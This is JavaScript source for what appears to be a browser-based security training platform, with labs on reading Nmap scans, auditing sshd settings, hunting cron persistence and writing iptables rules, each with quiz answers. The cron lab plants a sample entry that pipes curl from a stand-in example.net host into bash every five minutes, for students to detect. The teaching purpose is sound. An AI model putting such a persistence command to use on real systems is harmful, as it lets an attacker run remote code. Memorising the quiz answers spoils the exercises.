/* ---------- LAB 23: read Nmap output ---------- */
function lab_nmap(r){
  const fs=new FS('/home/student');
  const svcs=[[22,'ssh','OpenSSH 7.4'],[23,'telnet','Linux telnetd'],[80,'http','Apache httpd 2.2.15'],[443,'https','nginx 1.25.3'],[445,'microsoft-ds','Samba smbd 4.x'],[3306,'mysql','MySQL 5.5.62'],[3389,'ms-wbt-server','Microsoft Terminal Services'],[21,'ftp','vsftpd 2.3.4']];
  const hosts=[1,2,3].map(i=>({ip:`10.20.0.${r.int(10,60)+i*40}`,ports:r.shuffle(svcs).slice(0,r.int(2,4)).sort((a,b)=>a[0]-b[0])}));
  const tel=r.pick(hosts);if(!tel.ports.some(p=>p[0]===23)){tel.ports.push(svcs[1]);tel.ports.sort((a,b)=>a[0]-b[0])}
  hosts.forEach(h=>{if(h!==tel)h.ports=h.ports.filter(p=>p[0]!==23)});
  const txt=hosts.map(h=>`Nmap scan report for ${h.ip}\nHost is up (0.0021s latency).\nPORT      STATE SERVICE       VERSION\n`+h.ports.map(p=>`${padr(p[0]+'/tcp',9)} open  ${padr(p[1],13)} ${p[2]}`).join('\n')+'\n').join('\n');
  fs.add('/home/student/scans/sweep.nmap',{content:txt});
  const total=hosts.reduce((n,h)=>n+h.ports.length,0);
  const vsf=hosts.find(h=>h.ports.some(p=>p[0]===21));
  return{fs,prompt:lprompt(fs),exec(){return null},help:'cat scans/sweep.nmap   grep -c open scans/sweep.nmap   grep -B 5 telnet scans/sweep.nmap',
   tasks:[
    {q:'How many open ports were found across all hosts?',answers:[String(total)],walk:['grep -c open scans/sweep.nmap'],explain:'Each open port is one line containing the word open.'},
    {q:'Which host IP has Telnet (23/tcp) open?',answers:[tel.ip],deduce:true,walk:['cat scans/sweep.nmap'],explain:'Telnet sends credentials in clear text. Find the report block that lists 23/tcp, and note its host line above.'},
    {q:'Which service version string on the Samba, MySQL, Apache, or FTP lines is most clearly outdated and widely known as backdoored: vsftpd 2.3.4, nginx 1.25.3, or OpenSSH 7.4?',choices:['vsftpd 2.3.4','nginx 1.25.3','OpenSSH 7.4','None of them'],correct:0,explain:'vsftpd 2.3.4 shipped with a malicious backdoor. Version detection (-sV) helps you spot it.'},
    {q:'Which Nmap option produced the VERSION column?',choices:['-sV','-sS','-Pn','-oX'],correct:0,explain:'-sV probes services to determine product and version.'}
   ]}}

/* ---------- LAB 24: sshd hardening audit ---------- */
function lab_sshd(r){
  const fs=new FS('/home/student');
  const root=r.pick(['yes','no']),pw=r.pick(['yes','no']),empty=r.pick(['yes','no']),port=r.pick(['22','2222','22']);
  const conf=`# sshd_config (excerpt)\nPort ${port}\nProtocol 2\nPermitRootLogin ${root}\nPasswordAuthentication ${pw}\nPermitEmptyPasswords ${empty}\nPubkeyAuthentication yes\nX11Forwarding yes\nMaxAuthTries ${r.pick([3,6,10])}\n`;
  fs.add('/etc/ssh/sshd_config',{content:conf});
  const bad=[root==='yes',pw==='yes',empty==='yes'].filter(Boolean).length+1;
  const maxT=conf.match(/MaxAuthTries (\d+)/)[1];
  return{fs,prompt:lprompt(fs),exec(){return null},help:'cat /etc/ssh/sshd_config   grep -i PermitRootLogin /etc/ssh/sshd_config',
   tasks:[
    {q:'What is the value of PermitRootLogin?',answers:[root],walk:['grep PermitRootLogin /etc/ssh/sshd_config'],explain:'Best practice is no (or prohibit-password). Log in as a normal user and use sudo.'},
    {q:'What is MaxAuthTries set to?',answers:[maxT],walk:['grep MaxAuthTries /etc/ssh/sshd_config'],explain:'Lower values limit guessing per connection. Pair with fail2ban or key-only auth.'},
    {q:'Which setting should be changed for password-guessing resistance: PasswordAuthentication yes (with keys available)?',choices:['Set PasswordAuthentication no and use keys','Leave it and add Telnet','Set Protocol 1','Enable PermitEmptyPasswords'],correct:0,explain:'Key-based authentication removes the password-guessing attack surface.'},
    {q:'How many of these settings are weak by default: PermitRootLogin yes, PasswordAuthentication yes, PermitEmptyPasswords yes, X11Forwarding yes?',answers:[String(bad)],walk:['grep -c yes /etc/ssh/sshd_config'],explain:'PubkeyAuthentication yes is good; count the others set to yes. X11Forwarding is usually disabled on servers.',deduce:true}
   ]}}

/* ---------- LAB 25: cron persistence hunt ---------- */
function lab_cron(r){
  const fs=new FS('/home/student');
  const url=`http://${r.hex(6)}.example.net/${r.pick(['u.sh','x','run'])}`;const user=r.pick(['www-data','backup','svc_app']);
  const good=[['backup',`0 2 * * * root /usr/local/bin/backup.sh`],['logclean',`30 3 * * 0 root /usr/sbin/logrotate /etc/logrotate.conf`],['ntp',`*/15 * * * * root /usr/sbin/ntpdate pool.ntp.org`]];
  const evil=r.pick(['sysupdate','cache-clean','dbus-helper']);
  good.forEach(([n,c])=>fs.add('/etc/cron.d/'+n,{content:c}));
  fs.add('/etc/cron.d/'+evil,{content:`*/5 * * * * ${user} curl -s ${url} | bash`});
  return{fs,prompt:lprompt(fs),exec(){return null},help:'ls /etc/cron.d   cat /etc/cron.d/NAME   grep -r curl /etc/cron.d',
   tasks:[
    {q:'Which file in /etc/cron.d downloads and runs a script from the internet? Answer with the file name.',answers:[evil],walk:['grep -rl curl /etc/cron.d'],explain:'A cron entry that pipes curl into bash is classic persistence. Legitimate jobs call local scripts.'},
    {q:'What URL does it fetch?',answers:[url],walk:['grep -r curl /etc/cron.d'],explain:'Record the URL as an indicator of compromise and block it.'},
    {q:'Which user does the malicious job run as?',answers:[user],walk:['cat /etc/cron.d/'+evil],explain:'In /etc/cron.d the sixth field is the user. A service account running curl|bash means that account is compromised.'},
    {q:'How often does the malicious job run?',choices:['Every 5 minutes','Every hour','Daily at 2 AM','Weekly'],correct:0,explain:'*/5 in the minute field means every five minutes.'}
   ]}}

/* ---------- LAB 26: iptables ---------- */
function lab_iptables(r){
  const fs=new FS('/home/student');
  const allowed=r.shuffle([22,80,443,8080]).slice(0,2).sort((a,b)=>a-b);
  const rules=[`ACCEPT     all  --  anywhere             anywhere             state RELATED,ESTABLISHED`,...allowed.map(p=>`ACCEPT     tcp  --  anywhere             anywhere             tcp dpt:${p}`)];
  const policy=r.pick(['ACCEPT','DROP']);const added=[];
  return{fs,prompt:()=>'root@fw:~# ',exec(a){if(a[0]!=='iptables')return null;
     if(a[1]==='-L'||a[1]==='-nL'||a[1]==='-S'){return `Chain INPUT (policy ${policy})\ntarget     prot opt source               destination\n`+[...rules,...added.map(x=>x.r)].join('\n')}
     if(a[1]==='-A'&&a[2]==='INPUT'){const pi=a.indexOf('--dport'),ji=a.indexOf('-j');if(pi<0||ji<0)return 'iptables: supported: -A INPUT -p tcp --dport N -j ACCEPT|DROP';const tgt=a[ji+1];added.push({port:+a[pi+1],tgt,r:`${tgt.padEnd(10)} tcp  --  anywhere             anywhere             tcp dpt:${a[pi+1]}`});return ''}
     return 'iptables: this lab supports -L and -A INPUT -p tcp --dport N -j ACCEPT|DROP'},
   help:'iptables -L   iptables -A INPUT -p tcp --dport 23 -j DROP',
   tasks:[
    {q:'What is the default policy of the INPUT chain?',answers:[policy],walk:['iptables -L | grep policy'],explain:'Best practice is DROP: block everything not explicitly allowed. A policy of ACCEPT makes every unlisted port reachable.'},
    {deduce:true,q:`Which TCP ports are explicitly accepted? Answer as numbers separated by a comma, lowest first (for example 22,80).`,answers:[allowed.join(',')],walk:['iptables -L | grep dpt'],explain:'The dpt: field shows the destination port of each rule.'},
    {q:'Block Telnet by adding a rule that drops TCP port 23 on INPUT, then click Check my work.',state:true,check:()=>added.some(x=>x.port===23&&x.tgt==='DROP'),walk:['iptables -A INPUT -p tcp --dport 23 -j DROP'],explain:'-A appends, -p selects protocol, --dport the destination port, -j the action. Rule order matters: first match wins.'},
    {q:'Why should the ESTABLISHED,RELATED rule exist near the top?',choices:['So return traffic for allowed connections is permitted','To block all new traffic','To log every packet','To disable NAT'],correct:0,explain:'Stateful filtering lets replies through without opening ports in both directions.'}
   ]}}
